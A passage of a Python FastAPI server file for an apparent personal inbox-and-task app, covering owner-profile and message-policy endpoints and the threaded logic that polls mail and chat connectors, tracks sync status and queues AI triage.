    if ok: store.audit('doc', 0, 'reflect', ACTOR)
    return {'ok': True, 'reflected': ok}

class OwnerBody(BaseModel): name: str; email: str | None = None

@app.get('/api/owner')
def get_owner(): return {**store.owner(), 'tokens': list(store_mod.DOC_TOKENS)}

# ── About you (taskuary/whoami.py): what the system knows about its owner, in one place ──
@app.get('/api/whoami')
def whoami():
    from . import whoami as _w
    return _w.profile(store)

@app.patch('/api/whoami')
def whoami_save(body: dict):
    """The manual facts (phone, handles, title, bio, avatar choice) - plain whitelisted settings.
    Name and email keep going through PUT /api/owner, which retokens the docs."""
    from . import whoami as _w
    try: out = _w.save(store, body or {}, ACTOR)
    except ValueError as e: raise HTTPException(422, str(e))
    store.audit('setting', 0, 'profile', ACTOR, detail={'fields': sorted((body or {}).keys())})
    return out

@app.get('/api/whoami/avatar')
def whoami_avatar(style: str = 'monogram', seed: str = '', name: str = ''):
    """A preview: the same deterministic SVG the profile shows, for a style and seed not saved yet."""
    from . import whoami as _w
    if style not in _w.STYLES: raise HTTPException(422, f'style must be one of {", ".join(_w.STYLES)}')
    nm = name or (store.owner().get('owner') if store.owner().get('owner') != 'the owner' else '')
    return {'svg': _w.avatar_svg(nm, seed or nm or 'taskuary', style), 'style': style, 'seed': seed or nm or 'taskuary'}

@app.put('/api/owner')
def put_owner(body: OwnerBody):
    """Your name, in ONE place. SOUL.md and CODING.md refer to the owner nine times between them,
    so typing it in changed one of them and left a document that half called you by name and half
    called you John Smith. Saving here rewrites every literal occurrence of the OLD name into a
    {{owner}} token, so the documents convert themselves once and never drift again."""
    new = (body.name or '').strip()
    if not new: raise HTTPException(422, 'a name is required')
    return store_mod.set_owner(store, new, body.email, ACTOR)


@app.get('/api/policies')
def policies(): return {'data': store.list_policies(active_only=False)}

@app.post('/api/policies')
def save_policy(body: PolicyBody):
    fields = {k: (int(v) if k == 'Active' else v) for k, v in body.model_dump().items() if v is not None}
    if not fields.get('PolicyId') and not all(fields.get(k) for k in ('Name', 'Kind', 'Action', 'Reason')):
        raise HTTPException(422, 'new policies need Name, Kind, Action, Reason')
    # an action the engine does not know matches nothing, so a rule saved with one looks set and never fires
    if body.Action is not None and body.Action not in policy_engine.PRECEDENCE:
        raise HTTPException(422, 'A rule can skip, ignore or escalate a message - pick one of those three.')
    if body.Kind is not None and body.Kind not in policy_engine.KINDS:
        raise HTTPException(422, 'A rule matches on a keyword, a sender, a domain, an automated address or a first-time sender - pick one of those.')
    # a skip rule also reaches BACKWARDS: the sender's existing rows leave the timeline (policy.save)
    return policy_engine.save(store, fields, ACTOR)

@app.delete('/api/policies/{pid}')
def delete_policy(pid: int):
    """Gone, not just off. The rules "Not a task" writes by itself pile up, and a wrong one
    could only ever be switched off - the list kept every mistake. A skip rule's hidden history
    comes back first, exactly as switching it off would have done."""
    p = next((x for x in store.list_policies(active_only=False) if x['PolicyId'] == pid), None)
    if not p: raise HTTPException(404, 'policy not found')
    from . import recentlydeleted
    out = recentlydeleted.remove_policy(store, pid)            # kept under Recently deleted: Restore hides that history again
    store.audit('policy', pid, 'delete', ACTOR, detail={'name': p.get('Name'), 'restored': out['restored']})
    return {'ok': True, **out}

# THE NOTES PAGE IS GONE (the owner, 2026-10-27: "probably garbage, remove it"): /api/memory listed, added and switched off rows of a
# second memory that triage, the Advisor and agents read only on a matching word. Every row is a line of the memory now (memory.py),
# kept or forgotten on the Memory page or told to the Assistant (memory.remember / memory.wrong).

@app.get('/api/audit/recent')
def audit_recent(limit: int = 100): return {'data': store.list_audit(limit=max(1, min(limit, 500)))}

# Two lanes. The FULL lane reads every connector, judges the queue, watches CI and runs reports,
# one at a time in this process (the DB flag is only for the UI). The CHAT lane reads chat
# connectors on their own fast clock and has their lines judged ahead of the backlog - it used to
# share the full lane's lock, so an AI triage over a 3-day catch-up or a slow report kept Teams
# and WhatsApp from arriving for as long as it ran (PW-001). A connector type is read by ONE lane
# at a time, so dedupe never races two fetches of the same message.
_POLL_BUSY = threading.Lock()
_QUICK_LOCKS, _QUICK_GUARD = {}, threading.Lock()     # one lock per chat type: a hung WhatsApp fetch keeps only its own
def _quick_lock(typ: str) -> threading.Lock:
    with _QUICK_GUARD: return _QUICK_LOCKS.setdefault(typ, threading.Lock())
def _quick_busy() -> bool: return any(l.locked() for l in list(_QUICK_LOCKS.values()))
_LAST_POLL = [time.time()]      # startup's own catch-up counts as the first one
_HEARTBEAT = [0.0]              # ...and when we last wrote down that the app is still up
HEARTBEAT_TICK = 300
POLL_TICK = 30                  # how often the full loop wakes to look at the clock
QUICK_TICK = 5                  # the chat loop looks more often, so "every 30 seconds" means that
def poll_minutes() -> int:
    """Minutes between full polls, read in the one place both clocks and the caption ask (0 = off; junk = what it ships as)."""
    from .store import DEFAULT_SETTINGS
    try: return int(store.get_setting('poll_minutes') or 0)
    except (TypeError, ValueError): return int(DEFAULT_SETTINGS['poll_minutes'])
SLOW_CHAT_READ = 3.0            # a chat read past this is logged with its length: it is a late phone answer


def chat_read_line(types, added, took: float) -> str:
    """The log line for one chat poll, or ''. Only SLOW reads were logged, so "read 0 line(s)" was all the log ever said about
    WhatsApp and read as "nothing ever arrives" (2026-10-23). Every read that brought lines says so; a slow empty one says it was
    slow and that nothing was new; a quick empty one - the doorway's once-a-second read - says nothing."""
    what, n = ', '.join(types), int(added or 0)
    if n:
        from .timewords import plural
        return f"chat poll {what} read {plural(n, 'line')} in {took:.1f}s"
    return f"chat poll {what} slow ({took:.1f}s), nothing new" if took > SLOW_CHAT_READ else ''
DRAIN_WAIT = 45                 # the context gate's patience for its lines to be judged (the old lock wait)
CHAT_CONNECTORS = {'teams', 'slack', 'telegram', 'whatsapp', 'imessage', 'discord'}
CHAT_POLL_SECONDS = 30
_FETCHING = {}                  # connector type -> lane reading it right now
_FETCH_CV = threading.Condition()
_STATUS_LOCK = threading.Lock()
_STATUS_OWNERS = {}             # store id -> {token: {lane, what, at, store}}
_STATUS_SEQ = [0]
_BROUGHT = {}                   # store id -> receipt for the current or just-finished sync: {n, hours, at}
_DRAIN_WORKERS = {}             # store id -> DrainWorker which captured that exact store
_DRAIN_WORKERS_LOCK = threading.Lock()
_DRAIN_CLOSED = weakref.WeakSet()  # stores shutting down reject a late poll's drain submission


@contextlib.contextmanager
def _claim_fetch(types, lane, wait=False, timeout=None):
    """Atomically reserve the connector types this lane may fetch.

    The old check-then-register pair let two lanes both observe a free connector.  A unique owner
    token also prevents one lane's cleanup from releasing a newer claim after an exception race.
    A waiting correctness gate requires its complete requested set; background lanes take the
    currently available subset and retry skipped connectors on their next clock tick.
    """
    requested = list(dict.fromkeys(types))
    owner = object()
    with _FETCH_CV:
        if wait:
            ready = _FETCH_CV.wait_for(lambda: not any(t in _FETCHING for t in requested),
                                       timeout=timeout if timeout is not None else DRAIN_WAIT)
            claimed = requested if ready else []
        else:
            claimed = [t for t in requested if t not in _FETCHING]
        for t in claimed: _FETCHING[t] = (lane, owner)
    try:
        yield claimed
    finally:
        with _FETCH_CV:
            for t in claimed:
                if _FETCHING.get(t) == (lane, owner): _FETCHING.pop(t, None)
            _FETCH_CV.notify_all()


def _visible_status(owners):
    if not owners: return {'state': 'idle'}
    full = [x for x in owners.values() if x['lane'] == 'full']
    chosen = max(full or list(owners.values()), key=lambda x: x['seq'])
    return {'state': 'running', 'what': chosen['what'], 'at': chosen['at'],
            'phase': chosen['phase'], 'lane': chosen['lane'],
            **{k: chosen[k] for k in ('landed', 'back') if chosen.get(k)}}


def _status_write(target_store, owners):
    # the same banner again is no news: each write is a transaction AND an ingest-status push to every
    # open page, and an idle phone doorway was sending the identical "idle" two or three times a second (P13)
    st = json.dumps(_visible_status(owners))
    # ...and a banner is never worth a sync: a writer holding the database past its timeout raised "database is locked" here and
    # threw away the poll that only wanted to say it was running (2026-10-29) - the next write says it again
    try:
        if target_store.get_setting('ingest_status') != st: target_store.set_setting('ingest_status', st, 'system')
    except sqlite3.OperationalError as e: logger.debug(f'ingest status not written: {e}')


def _status_begin(target_store, lane, what):
    token = object()
    with _STATUS_LOCK:
        _STATUS_SEQ[0] += 1
        owners = _STATUS_OWNERS.setdefault(id(target_store), {})
        # Overlapping lanes share one visible run. Only a fresh start retires its receipt.
        if not owners: _BROUGHT.pop(id(target_store), None)
        owners[token] = {'store': target_store, 'lane': lane, 'what': what, 'phase': 'fetching',
                         'at': datetime.now().isoformat(sep=' ', timespec='seconds'),
                         'seq': _STATUS_SEQ[0]}
        _status_write(target_store, owners)
    return token


def _status_progress(target_store, token, what, *, phase=None, landed=None, back=None):
    """`landed` is how many messages this sync has brought in so far, `back` the hours a first read reaches back (0 when no
    connection is read for the first time): the numbers the line beside Sync now says (syncTiming.syncLine)."""
    with _STATUS_LOCK:
        owners = _STATUS_OWNERS.get(id(target_store), {})
        if token not in owners: return
        owners[token]['what'] = what
        if phase is not None: owners[token]['phase'] = phase
        if landed is not None: owners[token]['landed'] = landed
        if back is not None: owners[token]['back'] = back
        owners[token]['at'] = datetime.now().isoformat(sep=' ', timespec='seconds')
        _status_write(target_store, owners)


def _status_end(target_store, token):
    with _STATUS_LOCK:
        owners = _STATUS_OWNERS.get(id(target_store), {})
        done = owners.pop(token, None) or {}
        # ...and what it brought, said for a moment once it is over ("brought in 212 from the last 3 days") - kept BEFORE the idle
        # write, which is what tells the page to look. An empty lane preserves a sibling's count.
        if done.get('landed') or done.get('back'):
            _BROUGHT[id(target_store)] = {'n': done.get('landed') or 0, 'hours': done.get('back') or 0, 'at': time.time()}
        _status_write(target_store, owners)
        if not owners: _STATUS_OWNERS.pop(id(target_store), None)


def _drain_worker(target_store):
    from . import ingest as ingest_mod
    key = id(target_store)
    with _DRAIN_WORKERS_LOCK:
        if target_store in _DRAIN_CLOSED:
            raise RuntimeError('triage drain is closed for this store')
        worker = _DRAIN_WORKERS.get(key)
        if worker is None:
            worker = ingest_mod.DrainWorker(target_store, lambda: _llm(target_store))
            _DRAIN_WORKERS[key] = worker
        return worker


def join_drains(target_store=None, timeout=None) -> bool:
    """Wait for the exact store's queued triage; used by shutdown and isolated fixtures."""
    target = target_store or store
    with _DRAIN_WORKERS_LOCK: worker = _DRAIN_WORKERS.get(id(target))
    return True if worker is None else worker.join(timeout)


def _open_drain_workers(target_store=None) -> bool:
    """Admit drains for a new lifecycle only after an older worker has fully stopped."""
    target = target_store or store
    key = id(target)
    with _DRAIN_WORKERS_LOCK:
        worker = _DRAIN_WORKERS.get(key)
        if worker and worker.active: return False
        if worker: _DRAIN_WORKERS.pop(key, None)
        _DRAIN_CLOSED.discard(target)
    return True


def _close_drain_workers(timeout=None, target_store=None) -> bool:
    with _DRAIN_WORKERS_LOCK:
        # closing everything closes the app's own store too, worker or not: left open, a drain a finished request
        # queued a moment later starts a new worker on it after the close (a macOS CI flake, 2026-10-18)
        targets = [target_store] if target_store is not None else [*{id(o): o for o in [store, *(w.store for w in _DRAIN_WORKERS.values())] if o is not None}.values()]
        keys = [id(target) for target in targets]
        _DRAIN_CLOSED.update(targets)
        workers = [(key, _DRAIN_WORKERS.get(key)) for key in keys if _DRAIN_WORKERS.get(key)]
    end = None if timeout is None else time.monotonic() + timeout
    ok = True
    for key, worker in workers:
        left = None if end is None else max(0, end - time.monotonic())
        stopped = worker.close(left)
        if stopped:
            with _DRAIN_WORKERS_LOCK:
                if _DRAIN_WORKERS.get(key) is worker: _DRAIN_WORKERS.pop(key, None)
        ok = stopped and ok
    return ok




def _latest_context_message(task_id: int = None, message_id: int = None):
    """Newest inbound line in exactly the context an action is about."""
    if task_id:
        return store.last_inbound_on_task(task_id)
    m = store.get_message(message_id) if message_id else None
    if not m: return None
    cid = m.get('ConversationId')
    return store.last_inbound_in(cid) if cid else m


def _refresh_for_finish(_store, task_id: int, message_id: int) -> dict:
    """wrapup.finish's refresh (PW-235): the conversation is read from its provider before the result becomes a reply."""
    if _store is not store:
        raise RuntimeError('completion refresh belongs to a different store')
    return _refresh_chat_context(task_id=task_id, message_id=message_id)


def _refresh_chat_context(task_id: int = None, message_id: int = None) -> dict:
    """Synchronize a live chat before its stored text is used to answer or act.

    The background clock keeps the screen lively; this is the correctness gate.  If an Assistant
    answer, draft, approval, or agent launch is about a chat, its provider is read first and the
    newly ingested lines are attached/triaged before the context is built.
    """
    before = _latest_context_message(task_id, message_id)
    channel = str((before or {}).get('Channel') or '').lower()
    # email is refreshed too (PW-049): through the connector behind the mailbox the message arrived in,
    # incrementally - the poll is a watermark read, and the chain is completed by chains.py, never re-downloaded
    if channel == 'email':
        mailbox = str((before or {}).get('SourceName') or '').lower()
        src = next((x for x in store.list_sources(active_only=False) if x.get('Channel') == 'email' and str(x.get('Address') or '').lower() == mailbox), None)
        conn = store.get_connector(src['ConnectorId']) if src and src.get('ConnectorId') else None
        types = [str(conn.get('Type') or '').lower()] if conn and conn.get('Active') else []
    elif channel in CHAT_CONNECTORS: types = [channel]
    else: return {'polled': False, 'newer': False, 'before': before, 'after': before, 'added': 0}
    connectors = [c for c in store.list_connectors()
                  if c.get('Active') and str(c.get('Type') or '').lower() in types]
    if not types or not connectors:
        return {'polled': False, 'newer': False, 'before': before, 'after': before, 'added': 0, 'channel': channel}
    added = _poll_reports(0, what=f'refreshing {channel} context', only=types, wait=True)
    if added is False:
        raise RuntimeError('messages are still syncing; I did not use stale chat context - try again in a moment')
    failed = [store.get_connector(c['ConnectorId']) for c in connectors]
    failed = [c for c in failed if c and c.get('LastError')]
    if failed:
        raise RuntimeError(f"I could not refresh {channel}, so I did not use stale chat context: {failed[0]['LastError']}")
    after = _latest_context_message(task_id, message_id)
    newer = bool(after and (not before or after.get('MessageId') != before.get('MessageId')))
    if newer:
        from . import funnel
        funnel.invalidate()
    return {'polled': True, 'newer': newer, 'before': before, 'after': after,
            'added': int(added or 0), 'channel': channel}


from . import wrapup as _wrapup
_wrapup.REFRESH = _refresh_for_finish
# ...and the chat's own repair of a connection that stopped (troubleshoot.repair): one type through the chat lane, waited on
from . import troubleshoot as _troubleshoot
_troubleshoot.SYNC = lambda typ: _poll_reports(0, what=f'syncing {typ}', only=[typ], wait=True)


def poll_forever():
    """The background sync the Timeline has always PROMISED - made by the server, at last.

    It used to be the BROWSER'S: a setInterval living inside the Timeline tab. So it stopped
    the moment you opened Board or Tasks, because that tab unmounts; it restarted its ten-minute
    countdown every time a filter changed the effect's dependencies; and with no window open
    nothing polled at all - which also meant a report scheduled for 8am Monday only ran if
    somebody happened to have the Timeline on screen at 8am on Monday. The mailbox does not care
    which tab is open, so the clock does not live there any more.

    This is the FULL lane's clock only. The chat clock is quick_forever, on its own thread: while
    this loop sits inside a long sync, a branch here could never fire."""
    _walk_settled()
    while True:
        if spawn.closing(): time.sleep(POLL_TICK); continue      # quit is final: no poll, no read once it is asked
        try:
            # the heartbeat sits OUTSIDE the sync switch on purpose: poll_minutes 0 means
            # "do not go and look", not "the app is closed", and a check that reads arrivals
            # rather than the scheduler has to be able to tell those two apart (TQ-0451)
            if time.time() - _HEARTBEAT[0] >= HEARTBEAT_TICK:
                _HEARTBEAT[0] = time.time(); note_app_up(store)
            mins = poll_minutes()
            if mins > 0 and time.time() - _LAST_POLL[0] >= mins * 60:
                _poll_reports(0, what='syncing')
        except Exception as e:
            logger.warning(f'scheduled poll failed: {e}')      # a bad cycle must not end the loop
        time.sleep(POLL_TICK)


DOORWAY_TICK = 1.0              # the assistant chat is a conversation, not a mailbox - see doorway_forever


# the share-only port (sharing.py), opened at start when links are on - named, so the tests' lifespan guard can stop it like the loops
def share_start():
    from . import sharing
    sharing.sync_listener(store)


def doorway_forever():
    """THE DOORWAY IS NOT ON THE MAIL CLOCK. A message the owner types to the assistant in WhatsApp or
    Telegram waited for that connector's 30-second tick before anything even read it, so a two-step
    walk cost a minute of silence (the owner, 2026-09-15: "30 [seconds] is for incoming. talking to
    whatsapp through assistant should be instant").

    Only connectors that carry an Assistant chat are read here (remote_assistant.polls), and the read
    is the SAME one the chat clock does - the per-type lock in _poll_quick means whichever gets there
    first wins and the other tick is a no-op, and remote_assistant._claim makes a message answered by
    both readers answer once. Nothing else about the poll changes: no reports, no CI."""
    _walk_settled()                 # the phone IS the walk: it must not answer from yesterday's
    while True:
        if spawn.closing(): time.sleep(DOORWAY_TICK); continue      # quit is final: no poll, no read once it is asked
        try:
            from . import agentchannels, assistant_bots, remote_assistant
            types = []
            rows = store.list_connectors()
            assistant_bots.reconcile(store, rows)
            for c in rows:
                if c.get('Active') and c.get('Type') not in types and (remote_assistant.polls(store, c)
                        or c.get('Type') in ('whatsapp', 'telegram') and agentchannels.polls(store, c)):
                    types.append(c['Type'])
            if types: _poll_on_quick_clock(types, timer=False, quiet=True)     # every tick, whatever the chat clock says
        except Exception as e:
            logger.debug(f'doorway poll failed: {e}')
        time.sleep(DOORWAY_TICK)


def quick_forever():
    """The chat clock. poll_minutes 0 is "background sync off", and that includes this clock.

    It also carries the by-the-way push: while the walk is in a phone chat, an interruption has to
    go THERE, and an agent raising its hand is not something a mailbox poll would ever discover.
    That is why it sits outside the sync switch and throttles itself (remote_assistant.push_alerts).
    The WhatsApp launch grace is the poll's own now (messengers.poll_whatsapp -> wabridge.ready)."""
    _walk_settled()                 # an alert put down in the old chat may speak once more - after the new chat exists
    while True:
        if spawn.closing(): time.sleep(QUICK_TICK); continue      # quit is final: no poll, no read once it is asked
        try:
            from . import remote_assistant, welcome
            welcome.flush(store, wait=False)              # the presses kept since the last tick (welcome.pressed)
            try: remote_assistant.push_alerts(store)
            except Exception as e: logger.warning(f'could not send an interruption to the chat: {e}')
            if poll_minutes() > 0:
                quick = _quick_due()
                if quick: _poll_on_quick_clock(quick)
                from . import filing
                filing.read_back_soon(store)              # mail read here, marked read in its mailbox where its card says so
        except Exception as e:
            logger.exception(f'chat poll failed: {e}')
        time.sleep(QUICK_TICK)


# A chat channel on the ten-minute mailbox clock is a slow conversation. Chat connectors default
# to the 30-second clock; poll_seconds can make one slower (or explicitly zero to leave it only on
# the global clock). The quick pass polls ONLY those connectors and runs no reports or CI.
_QUICK_LAST = {}
_QUICK_TIMER = threading.local()


def _poll_on_quick_clock(types, timer: bool = True, quiet: bool = False):
    """Each due chat type on its own thread, marked for the due recheck. One shared chat lane meant a
    bridge that hung for forty seconds skipped every Teams, Slack and Telegram tick in between; now a
    slow type holds only its own lock (_poll_quick) and this tick waits for it no longer than the clock.

    `timer=False` is the doorway's read: it is NOT subject to the chat clock's cadence. Marked as a
    timer read, the doorway's one-second tick was filtered by _quick_due and actually read the
    assistant chat once per poll_seconds - thirty seconds - so "next" typed on the phone sat unheard
    for up to half a minute while the reply itself takes half a second (measured 2026-09-20).

    `quiet=True` is the doorway too: a read that finds nothing leaves the banner alone (_poll_quick).
    With one type there is no other type to keep on time, so it is read on the doorway's own thread
    rather than on a fresh thread every second; the type lock still makes a hung read skip, not stack."""
    def one(typ):
        _QUICK_TIMER.active, _QUICK_TIMER.quiet = timer, quiet
        try: _poll_reports(0, what='syncing', only=[typ])
        except Exception as e: logger.exception(f'chat poll failed ({typ}): {e}')   # with the traceback: 'unhashable type: dict' twice, and no line to go to
        finally: _QUICK_TIMER.active = _QUICK_TIMER.quiet = False
    types = list(dict.fromkeys(types))
    if quiet and len(types) == 1: return one(types[0])
    threads = [threading.Thread(target=one, args=(t,), name=f'quick-{t}', daemon=True) for t in types]
    for th in threads: th.start()
    deadline = time.monotonic() + QUICK_TICK
    for th in threads: th.join(max(0.0, deadline - time.monotonic()))

def _quick_due() -> list:
    due = []
    for c in store.list_connectors():
        if not c['Active']: continue
        try:
            cfg = json.loads(c.get('ConfigJson') or '{}')
            raw = cfg.get('poll_seconds') if isinstance(cfg, dict) else 0
            # blank is "the default", as the card says - a cleared field saved as '' is not an explicit 0
            if raw is None or str(raw).strip() == '': raw = CHAT_POLL_SECONDS if c.get('Type') in CHAT_CONNECTORS else 0
            secs = int(str(raw).strip())
        except (TypeError, ValueError): secs = 0
        if secs > 0 and time.time() - _QUICK_LAST.get(c['Type'], 0) >= secs:
            due.append(c['Type'])
    return due

def _reading(target_store, status, what, types, backfill_hours: float = 0):
    """A sync's progress as its status carries it: what it is reading, how many it has brought in (channels._Tally), and - when a
    connection is read for the first time - how far back that read goes (channels.first_read_hours). The owner, 2026-11-10: "we
    need the app to say how far back it's going and next to the word sync show brin[g]ing in emails count"."""
    from .channels import _poll_jobs, first_read_hours, reads_back
    # ...each first read its own card's window (channels.first_read_hours): the line says the farthest of them
    try: back = max([first_read_hours(target_store, c) for c, _ in _poll_jobs(target_store, types) if reads_back(target_store, c)] or [0])
    except Exception as e: back = 0; logger.warning(f'could not tell whether a first read is due: {e}')
    back = max(back, backfill_hours) if back else 0
    if status is not None: _status_progress(target_store, status, what, back=back)
    def say(kind, so_far): _status_progress(target_store, status, f'{what} · reading {kind}', landed=so_far)
    return say


def _poll_reports(backfill_hours: float = 0, what: str = 'syncing',
                  only=None, wait: bool = False):
    """The full lane; `only` hands the call to the chat lane (_poll_quick) instead."""
    if only is not None:
        return _poll_quick(only, what, wait, timer=bool(getattr(_QUICK_TIMER, 'active', False)),
                           quiet=bool(getattr(_QUICK_TIMER, 'quiet', False)))
    target_store = store                 # a test or shutdown cannot retarget work already started
    # one full poll at a time, enforced by a lock instead of the old 10-minute timestamp guard: a
    # slow catch-up (CLI triage over a 3-day backfill) legitimately outlives 10 minutes, so
    # the timeline's auto-sync kept starting SECOND polls over the same watermarks - each one
    # rewriting 'running', and the "catching up" banner never ended.
    acquired = _POLL_BUSY.acquire(timeout=DRAIN_WAIT) if wait else _POLL_BUSY.acquire(blocking=False)
    if not acquired:
        logger.info('poll already running - skipped'); return False
    _LAST_POLL[0] = time.time()  # a manual Sync now resets the clock too, so the timer
                                 # does not fire again moments later over the same watermarks
    status = _status_begin(target_store, 'full', what)
    # WHERE A PASS SPENDS ITS TIME, in one line at the end. The startup catch-up sat behind the
    # "catching up" banner for minutes with nothing in the log between its phases, so "startup took
    # almost 10 minutes" (the owner, 2026-09-18) could not be answered: reading the mailboxes, judging
    # the arrivals, or running the reports? Each phase stamps here; the line at the end says which.
    t0, spent = time.monotonic(), {}
    def _lap(name):
        nonlocal t0
        now = time.monotonic(); spent[name] = spent.get(name, 0.0) + now - t0; t0 = now
    try:
        # the morning's Remind me dates and the due days, each filed as a note on its task so it is back on the rail -
        # BEFORE the catch-up: behind minutes of mail, a reminder came late on exactly the mornings it mattered (remind.tick)
        try:
            from . import remind
            remind.tick(target_store)
        except Exception as e:
            logger.warning(f'reminders failed: {e}')
        # channels FIRST: the Morning digest is a report over Taskuary's own data, and run
        # before the catch-up it would summarize yesterday while today sat in the mailbox
        from .channels import poll_channels, _poll_jobs
        # the ORIGINAL what is kept and appended to: "catching up on the last 3 day(s)" is
        # the context, "reading outlook" is the progress (its count rides `landed`: _reading), and
        # replacing the first with the second loses why the poll is running at all
        # show first, judge next: the poll stores every message as it reads it (the timeline
        # shows them at once, wearing 'triaging'), and the AI calls come afterwards, in order
        from . import ingest as ingest_mod
        # a type the chat lane is reading this very second is left to it (one lane per type)
        mine = list(dict.fromkeys(c['Type'] for c, _ in _poll_jobs(target_store)))
        with _claim_fetch(mine, 'full') as types:
            try:
                _say = _reading(target_store, status, what, types, backfill_hours)
                with ingest_mod.deferred():
                    added = poll_channels(target_store, backfill_hours, progress=_say, only=types) if types else 0
                # "checked" means every source was read: a type the chat lane held this cycle was not,
                # so the stamp waits for a cycle that read them all. Connector errors stay intact.
                if types and set(types) == set(mine):
                    target_store.set_setting('ingest_last_fetch_completed_at', str(time.time()), 'system')
            finally:
                # A full pass IS a chat attempt (PW-002). Stamp before releasing its connector
                # claims, so the quick clock cannot enter the release-to-stamp gap and duplicate it.
                now = time.time()
                for t in types:
                    if t in CHAT_CONNECTORS:
                        _QUICK_LAST[t] = now
        _lap('reading')
        def _left(n): _status_progress(target_store, status, f'{what} · processing messages' + (f' · {n} left' if n else ''), phase='triaging')
        # Drain progress runs after a judgement finishes. Publish the phase before
        # submitting so even the first slow judgement cannot still say "reading".
        _left(0)
        try:
            ticket = _drain_worker(target_store).submit(progress=_left)
            ticket.wait()                   # full sync/reports retain their established sequencing
            if ticket.error: logger.warning(f'deferred triage drain failed: {ticket.error}')
        except Exception as e:
            logger.warning(f'deferred triage drain failed: {e}')
        # ...and the rows an EARLIER sync could not judge, now that this one has a brain to ask.
        # After the drain, so today's arrivals are judged first and a still-dead endpoint is
        # discovered on them rather than on the backlog (ingest.retry_failed_triage).
        try:
            retried = ingest_mod.retry_failed_triage(target_store, _llm(target_store))
            if retried: _status_progress(target_store, status, f'{what} · {retried} retried', phase='triaging')
        except Exception as e:
            logger.warning(f'retrying stranded triage failures failed: {e}')
        _lap('judging')
        # the git loop: a task's PR is watched here, and a red build goes back to the agent
        # that wrote the code (ci.py)
        _status_progress(target_store, status, what, phase='checking')
        try:
            from . import ci
            ci.poll(target_store)
        except Exception as e:
            logger.warning(f'CI poll failed: {e}')
        try:                                            # ...and an outside pull request being fixed in GitHub's cloud (cloudfix.py)
            from . import cloudfix
            cloudfix.poll(target_store)
        except Exception as e:
            logger.warning(f'cloud fix poll failed: {e}')
        # the agent wall composts once a day: yesterday's notes become one summary per checkout,
        # so what an agent reads tomorrow is what still matters (blackboard.roll_up)
        try:
            blackboard.roll_daily(target_store)
        except Exception as e:
            logger.warning(f'the wall roll-up failed: {e}')
        try:                                            # ...and archived chats past their keep-days go, once a day (retention.py)
            from . import retention
            retention.tick(target_store)
        except Exception as e:
            logger.warning(f'chat retention skipped: {e}')
        try:                                            # the bridge's log is on the same daily clock
            from . import wabridge
            wabridge.trim_log(target_store)
        except Exception as e:
            logger.warning(f'whatsapp log trim skipped: {e}')
        try:                                            # the outcome ledger: resolve what is old enough to judge, once a day (outcomes.py)
            from . import outcomes
            outcomes.sweep_if_due(target_store)
        except Exception as e:
            logger.warning(f'outcome sweep skipped: {e}')
        try:                                            # ...and nothing fell through: the aged ask, the open task in no state (sweep.py)
            from . import sweep
            sweep.run_if_due(target_store)
        except Exception as e:
            logger.warning(f'loose-end check skipped: {e}')
        try:                                            # ...and the owner's manager and reports from Microsoft's directory, once a day (orgchart.py)
            from . import orgchart
            orgchart.sync_if_due(target_store)
        except Exception as e:
            logger.warning(f'org chart read skipped: {e}')
        try: skills.purge()                          # ...and a skill deleted KEEP_DAYS ago leaves Recently deleted (skills.py)
        except Exception as e: logger.warning(f'deleted skills not purged: {e}')
        try:                                            # ...and what Recently deleted has kept its time goes for good (recentlydeleted.py)
            from . import recentlydeleted; recentlydeleted.purge(target_store)
        except Exception as e: logger.warning(f'Recently deleted not purged: {e}')
        _lap('housekeeping')
        return added
    finally:
        try:
            if spent:
                total = sum(spent.values())
                logger.info(f"full pass ({what}) took {total:.0f}s: " + ' · '.join(f'{k} {v:.0f}s' for k, v in spent.items()))
        finally:
            try: _status_end(target_store, status)
            finally: _POLL_BUSY.release()


def _poll_quick(only, what: str = 'syncing', wait: bool = False, timer: bool = False, quiet: bool = False):
    """The chat lane: read ONLY these connector types, put their lines first on the one ordered
    drain worker, and release the fetch clock - no CI, no reports.

    Returns what it added, or False when nothing was read: the lane was busy, every type was in
    the full lane's hands, or the fetch failed - and with wait=True (the context gate before an
    answer about a chat) also waits until its lines' complete routes finish within DRAIN_WAIT. The fast
    clock is stamped when an ATTEMPT ENDS, success or failure: a broken connector retries one
    interval later, while an attempt that never ran is not stamped and is due again next tick.
    A full lane owns the visible banner while both are active; either lane remains truthful when
    the other finishes first."""
    target_store = store                 # every asynchronous drain keeps this exact store
    lim = DRAIN_WAIT if wait is True else float(wait or 0)          # `wait`: True (the gate's own patience) or seconds
    deadline = time.monotonic() + lim if wait else None
    held = [t for t in dict.fromkeys(only)
            if (_quick_lock(t).acquire(timeout=lim) if wait else _quick_lock(t).acquire(blocking=False))]
    if not held:
        # named, and only when the wait is long enough to be the reason a chat answer is late: the
        # live log had 161 anonymous "skipped" lines and nothing to say which lane or how long
        logger.info(f"chat poll already running - skipped {', '.join(dict.fromkeys(only))}"); return False
    only = held                          # a type another tick still holds is left to it; it is due again next tick
    ticket, added, fresh_channels = None, False, []
    try:
        remaining = max(0, deadline - time.monotonic()) if wait else None
        with _claim_fetch(list(dict.fromkeys(only)), 'quick', wait=wait, timeout=remaining) as types:
            # The timer computed its due list before admission. A full fetch may have completed
            # and stamped one of these connectors meanwhile; recheck while our claim closes that
            # stale-decision race. Explicit context refreshes intentionally bypass the cadence.
            if timer:
                still_due = set(_quick_due())
                types = [typ for typ in types if typ in still_due]
            if types:
                # QUIET is the doorway's once-a-second read: shown as "syncing" it flickered the caption
                # every second and pushed three status writes a second at every open page while nothing
                # came in (P13). It shows only when it brought something; a failure still logs below.
                status = None if quiet else _status_begin(target_store, 'quick', what)
                try:
                    from .channels import CH2SRC, poll_channels
                    from . import ingest as ingest_mod
                    fresh_channels = list(dict.fromkeys(CH2SRC[t] for t in types if t in CH2SRC))
                    _say = None if quiet else _reading(target_store, status, what, types)    # the doorway's read never asks
                    t_read = time.monotonic()
                    with ingest_mod.deferred():
                        added = poll_channels(target_store, 0, progress=_say, only=types)
                    if quiet and added: status = _status_begin(target_store, 'quick', f"{what} · reading {', '.join(types)}")
                    # a slow read is the whole latency of a phone turn: the doorway cannot hand the
                    # owner's line to the assistant until this returns (the owner, 2026-09-20:
                    # "hitting next or 3 in whatsapp takes a while")
                    if said := chat_read_line(types, added, time.monotonic() - t_read): logger.info(said)
                    ticket = _drain_worker(target_store).submit(fresh=fresh_channels, only_fresh=True)
                except Exception as e:
                    logger.exception(f"chat poll failed ({', '.join(types)}): {e}")
                finally:
                    now = time.time()
                    for t in types:
                        _QUICK_LAST[t] = now
                    if status is not None: _status_end(target_store, status)
    finally:
        for t in held: _quick_lock(t).release()
